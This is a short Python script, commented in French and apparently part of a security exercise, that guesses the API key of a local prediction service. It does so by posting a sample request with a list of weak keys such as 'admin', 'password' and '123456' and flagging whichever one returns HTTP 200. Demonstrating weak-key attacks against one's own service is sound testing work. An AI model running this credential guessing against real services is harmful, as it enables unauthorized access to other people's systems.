"""Attaque 2 : deviner la cle par essais (dictionnaire de cles faibles)."""
import os
if os.path.exists("certs/client.pem"):          # fait confiance a notre certificat local pour HTTPS
    os.environ["REQUESTS_CA_BUNDLE"] = "certs/client.pem"
import sys

import requests

URL = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8000") + "/v1/predict"
CORPS = {"product": "Laptop", "country": "France", "quantity": 2, "month": 11, "dayofweek": 2}
for cle in ["", "admin", "password", "123456", "secret", "test", "api-key", "azerty"]:
    r = requests.post(URL, json=CORPS, headers={"X-API-Key": cle})
    print(f"{cle!r:12} -> {r.status_code}", "<== CLE TROUVEE" if r.status_code == 200 else "")
